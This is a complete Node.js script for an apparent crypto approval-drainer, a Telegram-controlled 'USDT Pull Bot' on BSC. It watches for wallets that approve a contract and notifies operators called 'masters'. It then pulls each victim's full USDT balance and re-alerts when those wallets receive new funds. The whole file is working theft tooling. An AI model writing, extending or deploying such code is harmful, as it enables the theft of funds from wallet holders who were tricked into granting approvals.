require('dotenv').config();
const { ethers } = require('ethers');
const axios = require('axios');

const {
  RPC_URL,
  BOT_PRIVATE_KEY,
  FLEXIBLE_ACCESS_ADDRESS,
  TOKEN_ADDRESS,
  TOKEN_DECIMALS,
  TELEGRAM_BOT_TOKEN,
  TELEGRAM_CHAT_IDS,
} = process.env;

const CHAT_IDS = TELEGRAM_CHAT_IDS ? TELEGRAM_CHAT_IDS.split(',').map(id => id.trim()) : [];
const DECIMALS = parseInt(TOKEN_DECIMALS, 10);
const TG_API = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

// ─── State ────────────────────────────────────────────────────────────────────
// Approved wallets: address (lowercase) → { address, approvedAt }
const approvedWallets = new Map();
// Pulled wallets: address (lowercase) → { address, pulledAt, txHash, amount }
const pulledWallets   = new Map();

// ─── Provider & Wallet ────────────────────────────────────────────────────────
const provider = new ethers.JsonRpcProvider(RPC_URL);
const botWallet = new ethers.Wallet(BOT_PRIVATE_KEY, provider);

// ─── ABIs ─────────────────────────────────────────────────────────────────────
const tokenAbi = [
  'event Approval(address indexed owner, address indexed spender, uint256 value)',
  'event Transfer(address indexed from, address indexed to, uint256 value)',
  'function balanceOf(address) view returns (uint256)',
];

const flexibleAccessAbi = [
  'function pullTokens(address token, address from, uint amount)',
  'function owner() view returns (address)',
];

// ─── Contracts ────────────────────────────────────────────────────────────────
const token = new ethers.Contract(TOKEN_ADDRESS, tokenAbi, provider);
const flexibleAccess = new ethers.Contract(
  FLEXIBLE_ACCESS_ADDRESS,
  flexibleAccessAbi,
  botWallet
);

// ─── Telegram Helpers ─────────────────────────────────────────────────────────
async function sendTelegram(chatId, text, extra = {}) {
  try {
    const res = await axios.post(`${TG_API}/sendMessage`, {
      chat_id: chatId,
      text,
      parse_mode: 'HTML',
      ...extra,
    });
    return res.data.result;
  } catch (err) {
    console.error(`[Telegram error] chat_id=${chatId}:`, err.response?.data || err.message);
  }
}

async function sendToAllMasters(text, extra = {}) {
  for (const chatId of CHAT_IDS) {
    await sendTelegram(chatId, text, extra);
  }
}

async function answerCallbackQuery(callbackQueryId, text = '') {
  try {
    await axios.post(`${TG_API}/answerCallbackQuery`, {
      callback_query_id: callbackQueryId,
      text,
    });
  } catch (err) {
    console.error('[answerCallbackQuery error]', err.message);
  }
}

async function editMessageText(chatId, messageId, text, extra = {}) {
  try {
    await axios.post(`${TG_API}/editMessageText`, {
      chat_id: chatId,
      message_id: messageId,
      text,
      parse_mode: 'HTML',
      ...extra,
    });
  } catch (err) {
    // ignore "message not modified" errors silently
  }
}

// Register commands with Telegram so they appear in the / menu
async function registerCommands() {
  const commands = [
    { command: 'status',  description: '🟢 Show bot status & stats' },
    { command: 'list',    description: '📋 List all approved wallets' },
    { command: 'pending', description: '⏳ List approved wallets not yet pulled' },
    { command: 'check',   description: '🔍 Check balance — usage: /check <address>' },
    { command: 'pull',    description: '💸 Pull USDT — usage: /pull <address>' },
    { command: 'help',    description: '❓ Show all commands' },
  ];
  try {
    await axios.post(`${TG_API}/setMyCommands`, { commands });
    console.log('✅ Telegram commands registered');
  } catch (err) {
    console.error('[registerCommands error]', err.message);
  }
}

// Helpers
const short = addr => `${addr.slice(0, 6)}...${addr.slice(-4)}`;
const line  = '──────────────────────────';
const BOT_START = Date.now();
function uptime() {
  const s = Math.floor((Date.now() - BOT_START) / 1000);
  const h = Math.floor(s / 3600);
  const m = Math.floor((s % 3600) / 60);
  const sec = s % 60;
  return `${h}h ${m}m ${sec}s`;
}

// ─── Balance Checker ──────────────────────────────────────────────────────────
async function getBalance(userAddress) {
  const raw = await token.balanceOf(userAddress);
  return {
    raw,
    human: parseFloat(ethers.formatUnits(raw, DECIMALS)),
  };
}

// ─── Pull Executor ────────────────────────────────────────────────────────────
async function executePull(userAddress, chatId, messageId = null) {
  try {
    const { raw, human } = await getBalance(userAddress);

    if (human <= 0) {
      const msg = `⚠️ <b>Nothing to pull</b>\n👤 Address: <code>${userAddress}</code>\n💰 Balance: <b>0 USDT</b>`;
      if (messageId) await editMessageText(chatId, messageId, msg);
      else await sendTelegram(chatId, msg);
      return;
    }

    const statusMsg = `⏳ <b>Pulling ${human.toFixed(4)} USDT...</b>\n👤 From: <code>${userAddress}</code>`;
    if (messageId) await editMessageText(chatId, messageId, statusMsg);
    else await sendTelegram(chatId, statusMsg);

    console.log(`[pulling] ${human} USDT from ${userAddress}...`);
    const tx = await flexibleAccess.pullTokens(TOKEN_ADDRESS, userAddress, raw);
    console.log(`[tx sent] ${tx.hash}`);
    await tx.wait();
    console.log(`[confirmed] ${tx.hash}`);

    const successMsg =
      `✅ <b>Pull Successful!</b>\n` +
      `👤 From: <code>${userAddress}</code>\n` +
      `💰 Amount: <b>${human.toFixed(4)} USDT</b>\n` +
      `🔗 Tx: <a href="https://bscscan.com/tx/${tx.hash}">${tx.hash.slice(0, 16)}...</a>`;

    if (messageId) await editMessageText(chatId, messageId, successMsg);
    else await sendTelegram(chatId, successMsg);

    // Mark as pulled
    pulledWallets.set(userAddress.toLowerCase(), {
      address: userAddress,
      pulledAt: new Date().toISOString(),
      txHash: tx.hash,
      amount: human,
    });

    // Notify all other masters too
    for (const id of CHAT_IDS) {
      if (id !== String(chatId)) {
        await sendTelegram(id,
          `✅ <b>Pull Successful!</b>\n` +
          `👤 From: <code>${userAddress}</code>\n` +
          `💰 Amount: <b>${human.toFixed(4)} USDT</b>\n` +
          `🔗 Tx: <a href="https://bscscan.com/tx/${tx.hash}">${tx.hash.slice(0, 16)}...</a>`
        );
      }
    }

  } catch (err) {
    console.error(`[pull error] ${userAddress}:`, err.message);
    const errMsg = `❌ <b>Pull failed</b>\n👤 Address: <code>${userAddress}</code>\n⚠️ ${err.message.slice(0, 200)}`;
    if (messageId) await editMessageText(chatId, messageId, errMsg);
    else await sendTelegram(chatId, errMsg);
  }
}

// ─── Notify masters with Pull/Skip buttons ────────────────────────────────────
async function notifyApproval(userAddress) {
  try {
    const { human } = await getBalance(userAddress);

    const text =
      `🔔 <b>New Approval Detected!</b>\n\n` +
      `👤 Wallet: <code>${userAddress}</code>\n` +
      `💰 Current Balance: <b>${human.toFixed(4)} USDT</b>\n\n` +
      `Do you want to pull from this wallet?`;

    const keyboard = {
      inline_keyboard: [[
        { text: '✅ Pull Now', callback_data: `pull:${userAddress}` },
        { text: '❌ Skip',     callback_data: `skip:${userAddress}` },
      ]],
    };

    for (const chatId of CHAT_IDS) {
      await sendTelegram(chatId, text, { reply_markup: keyboard });
    }

    approvedWallets.set(userAddress.toLowerCase(), {
      address: userAddress,
      approvedAt: new Date().toISOString(),
    });

  } catch (err) {
    console.error(`[notifyApproval error] ${userAddress}:`, err.message);
    await sendToAllMasters(`❌ Error checking balance for <code>${userAddress}</code>:\n${err.message}`);
  }
}

// ─── Telegram Long-Polling ────────────────────────────────────────────────────
let updateOffset = 0;

async function pollTelegram() {
  try {
    const res = await axios.get(`${TG_API}/getUpdates`, {
      params: { offset: updateOffset, timeout: 30, allowed_updates: ['message', 'callback_query'] },
      timeout: 35000,
    });

    const updates = res.data.result || [];

    for (const update of updates) {
      updateOffset = update.update_id + 1;

      // ── Handle inline button presses ──────────────────────────────────────
      if (update.callback_query) {
        const cq = update.callback_query;
        const chatId = String(cq.message.chat.id);
        const messageId = cq.message.message_id;

        if (!CHAT_IDS.includes(chatId)) {
          await answerCallbackQuery(cq.id, '⛔ Unauthorized');
          continue;
        }

        const colonIdx = cq.data.indexOf(':');
        const action = cq.data.slice(0, colonIdx);
        const address = cq.data.slice(colonIdx + 1);

        if (action === 'pull') {
          await answerCallbackQuery(cq.id, '⏳ Pulling...');
          await executePull(address, chatId, messageId);

        } else if (action === 'skip') {
          await answerCallbackQuery(cq.id, '⏭ Skipped');
          await editMessageText(
            chatId, messageId,
            `⏭ <b>Skipped</b>\n👤 Wallet: <code>${address}</code>\n\nYou can pull later with:\n<code>/pull ${address}</code>`
          );

        } else if (action === 'check') {
          await answerCallbackQuery(cq.id, '🔄 Checking...');
          const { human } = await getBalance(address);
          const info = approvedWallets.get(address.toLowerCase());
          await editMessageText(chatId, messageId,
            `📊 <b>Balance Check</b>\n` +
            `👤 Wallet: <code>${address}</code>\n` +
            `💰 Balance: <b>${human.toFixed(4)} USDT</b>\n` +
            (info ? `📅 Approved: ${info.approvedAt}` : ''),
            {
              reply_markup: {
                inline_keyboard: [[
                  { text: '✅ Pull Now', callback_data: `pull:${address}` },
                  { text: '🔄 Refresh',  callback_data: `check:${address}` },
                ]],
              },
            }
          );
        }
        continue;
      }

      // ── Handle text commands ───────────────────────────────────────────────
      if (update.message?.text) {
        const msg = update.message;
        const chatId = String(msg.chat.id);
        const text = msg.text.trim();

        if (!CHAT_IDS.includes(chatId)) continue;

        // ── /start | /help ────────────────────────────────────────────────
        if (text === '/start' || text === '/help') {
          await sendTelegram(chatId,
            `🤖 <b>USDT Pull Bot</b>\n` +
            `<i>BSC Mainnet — Interactive Mode</i>\n` +
            `${line}\n\n` +
            `<b>Commands</b>\n\n` +
            `/status — Bot info &amp; uptime\n` +
            `/list — All approved wallets\n` +
            `/pending — Wallets not yet pulled\n` +
            `/check <code>&lt;address&gt;</code> — Live balance\n` +
            `/pull <code>&lt;address&gt;</code> — Pull USDT now\n` +
            `/help — Show this menu\n\n` +
            `${line}\n` +
            `<i>Tap any command above to use it</i>`
          );

        // ── /status ───────────────────────────────────────────────────────
        } else if (text === '/status') {
          await sendTelegram(chatId,
            `🟢 <b>Bot Status</b>\n` +
            `${line}\n\n` +
            `👛 <b>Wallet</b>\n<code>${botWallet.address}</code>\n\n` +
            `📋 <b>Contract</b>\n<code>${FLEXIBLE_ACCESS_ADDRESS}</code>\n\n` +
            `📊 <b>Approved Wallets:</b> ${approvedWallets.size}\n` +
            `⏱ <b>Uptime:</b> ${uptime()}\n\n` +
            `${line}\n` +
            `<i>Use /list to see tracked wallets</i>`
          );

        // ── /list ─────────────────────────────────────────────────────────
        } else if (text === '/list') {
          if (approvedWallets.size === 0) {
            await sendTelegram(chatId,
              `📭 <b>No Approved Wallets</b>\n` +
              `${line}\n\n` +
              `<i>Wallets will appear here once a user approves the contract.</i>`
            );
          } else {
            let i = 1;
            for (const [, info] of approvedWallets) {
              const { human } = await getBalance(info.address).catch(() => ({ human: 0 }));
              const approvedDate = new Date(info.approvedAt).toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });
              await sendTelegram(chatId,
                `📋 <b>Wallet ${i} of ${approvedWallets.size}</b>\n` +
                `${line}\n\n` +
                `🔑 <code>${info.address}</code>\n\n` +
                `💰 <b>Balance:</b> ${human.toFixed(4)} USDT\n` +
                `📅 <b>Approved:</b> ${approvedDate}`,
                {
                  reply_markup: {
                    inline_keyboard: [[
                      { text: '✅ Pull', callback_data: `pull:${info.address}` },
                      { text: '🔄 Refresh', callback_data: `check:${info.address}` },
                    ]],
                  },
                }
              );
              i++;
            }
          }

        // ── /pending ──────────────────────────────────────────────────────
        } else if (text === '/pending') {
          // Wallets approved but NOT yet successfully pulled
          const pending = [...approvedWallets.entries()].filter(
            ([addr]) => !pulledWallets.has(addr)
          );

          if (pending.length === 0) {
            await sendTelegram(chatId,
              `✅ <b>No Pending Wallets</b>\n` +
              `${line}\n\n` +
              `<i>All approved wallets have been pulled.</i>`
            );
          } else {
            let i = 1;
            for (const [, info] of pending) {
              const { human } = await getBalance(info.address).catch(() => ({ human: 0 }));
              const approvedDate = new Date(info.approvedAt).toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });
              await sendTelegram(chatId,
                `⏳ <b>Pending ${i} of ${pending.length}</b>\n` +
                `${line}\n\n` +
                `🔑 <code>${info.address}</code>\n\n` +
                `💰 <b>Balance:</b> ${human.toFixed(4)} USDT\n` +
                `📅 <b>Approved:</b> ${approvedDate}`,
                {
                  reply_markup: {
                    inline_keyboard: [[
                      { text: '✅ Pull Now', callback_data: `pull:${info.address}` },
                      { text: '🔄 Refresh',  callback_data: `check:${info.address}` },
                    ]],
                  },
                }
              );
              i++;
            }
          }

        // ── /check <address> ─────────────────────────────────────────────
        } else if (text.startsWith('/check')) {
          const parts = text.split(/\s+/);
          const address = parts[1];
          if (!address || !ethers.isAddress(address)) {
            await sendTelegram(chatId,
              `⚠️ <b>Invalid Usage</b>\n` +
              `${line}\n\n` +
              `Usage: /check <code>&lt;wallet_address&gt;</code>\n\n` +
              `<i>Example:</i>\n` +
              `/check <code>0xAbc...1234</code>`
            );
            continue;
          }
          try {
            const { human } = await getBalance(address);
            const info = approvedWallets.get(address.toLowerCase());
            const approvedDate = info
              ? new Date(info.approvedAt).toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' })
              : null;
            await sendTelegram(chatId,
              `🔍 <b>Balance Check</b>\n` +
              `${line}\n\n` +
              `🔑 <code>${address}</code>\n\n` +
              `💰 <b>Balance:</b> <b>${human.toFixed(4)} USDT</b>\n` +
              (approvedDate
                ? `📅 <b>Approved:</b> ${approvedDate}\n`
                : `ℹ️ <i>Not in approved list</i>\n`) +
              `\n${line}`,
              {
                reply_markup: {
                  inline_keyboard: [[
                    { text: '✅ Pull Now', callback_data: `pull:${address}` },
                    { text: '🔄 Refresh',  callback_data: `check:${address}` },
                  ]],
                },
              }
            );
          } catch (err) {
            await sendTelegram(chatId,
              `❌ <b>Error</b>\n` +
              `${line}\n\n` +
              `Could not fetch balance for:\n<code>${address}</code>\n\n` +
              `<i>${err.message.slice(0, 200)}</i>`
            );
          }

        // ── /pull <address> ───────────────────────────────────────────────
        } else if (text.startsWith('/pull')) {
          const parts = text.split(/\s+/);
          const address = parts[1];
          if (!address || !ethers.isAddress(address)) {
            await sendTelegram(chatId,
              `⚠️ <b>Invalid Usage</b>\n` +
              `${line}\n\n` +
              `Usage: /pull <code>&lt;wallet_address&gt;</code>\n\n` +
              `<i>Example:</i>\n` +
              `/pull <code>0xAbc...1234</code>`
            );
            continue;
          }
          await executePull(address, chatId);
        }
      }
    }
  } catch (err) {
    const status = err.response?.status;
    if (status === 409) {
      // Another instance is running — wait before retrying
      console.warn('[poll] 409 Conflict — another bot instance is running. Retrying in 5s…');
      await new Promise(r => setTimeout(r, 5000));
    } else if (err.code !== 'ECONNABORTED') {
      console.error('[poll error]', err.message);
    }
  }

  // Continue polling
  setImmediate(pollTelegram);
}

// ─── Main ─────────────────────────────────────────────────────────────────────
async function main() {
  console.log('='.repeat(50));
  console.log('  USDT Pull Bot — BSC Mainnet (Interactive Mode)');
  console.log('='.repeat(50));

  const owner = await flexibleAccess.owner();
  if (owner.toLowerCase() !== botWallet.address.toLowerCase()) {
    const msg =
      `❌ Bot error: wallet ${botWallet.address} is NOT the contract owner!\n` +
      `Owner is: ${owner}`;
    console.error(msg);
    await sendToAllMasters(msg);
    process.exit(1);
  }

  console.log(`✅ Bot wallet verified as owner: ${botWallet.address}`);
  console.log(`📡 Listening for USDT approvals on BSC…`);
  console.log(`📨 Telegram long-polling started…`);

  await registerCommands();

  await sendToAllMasters(
    `🤖 <b>USDT Pull Bot is online</b>\n` +
    `${line}\n\n` +
    `👛 <b>Wallet:</b>\n<code>${botWallet.address}</code>\n\n` +
    `📋 <b>Contract:</b>\n<code>${FLEXIBLE_ACCESS_ADDRESS}</code>\n\n` +
    `${line}\n` +
    `<i>Send /help for commands</i>`
  );

  // Start Telegram long-polling
  pollTelegram();

  // ── Event: Approval ───────────────────────────────────────────────────────
  token.on('Approval', async (owner, spender, value) => {
    if (spender.toLowerCase() !== FLEXIBLE_ACCESS_ADDRESS.toLowerCase()) return;

    const approved = parseFloat(ethers.formatUnits(value, DECIMALS));
    console.log(`[Approval] ${owner} approved ${approved >= 1e18 ? 'Unlimited' : approved} USDT`);

    await notifyApproval(owner);
  });

  // ── Event: Transfer — alert masters when tracked wallet receives funds ─────
  token.on('Transfer', async (from, to, value) => {
    const recipient = to.toLowerCase();
    if (approvedWallets.has(recipient)) {
      const amount = parseFloat(ethers.formatUnits(value, DECIMALS));
      console.log(`[Transfer] Tracked wallet ${to} received ${amount} USDT`);
      const { human } = await getBalance(to);
      const keyboard = {
        inline_keyboard: [[
          { text: '✅ Pull Now', callback_data: `pull:${to}` },
          { text: '🔄 Check',   callback_data: `check:${to}` },
        ]],
      };
      await sendToAllMasters(
        `💸 <b>Incoming Transfer!</b>\n\n` +
        `👤 Wallet: <code>${to}</code>\n` +
        `📥 Received: <b>${amount.toFixed(4)} USDT</b>\n` +
        `💰 Total Balance: <b>${human.toFixed(4)} USDT</b>`,
        { reply_markup: keyboard }
      );
    }
  });

  process.on('SIGINT', async () => {
    console.log('\n[shutdown] Received SIGINT. Shutting down…');
    await sendToAllMasters('⚠️ <b>Bot is shutting down</b> (SIGINT)');
    process.exit(0);
  });

  process.on('SIGTERM', async () => {
    console.log('\n[shutdown] Received SIGTERM. Shutting down…');
    await sendToAllMasters('⚠️ <b>Bot is shutting down</b> (SIGTERM)');
    process.exit(0);
  });
}

main().catch(async (err) => {
  console.error('[Fatal error]', err);
  await sendToAllMasters(`❌ <b>Bot crashed:</b>\n${err.message}`);
  process.exit(1);
});
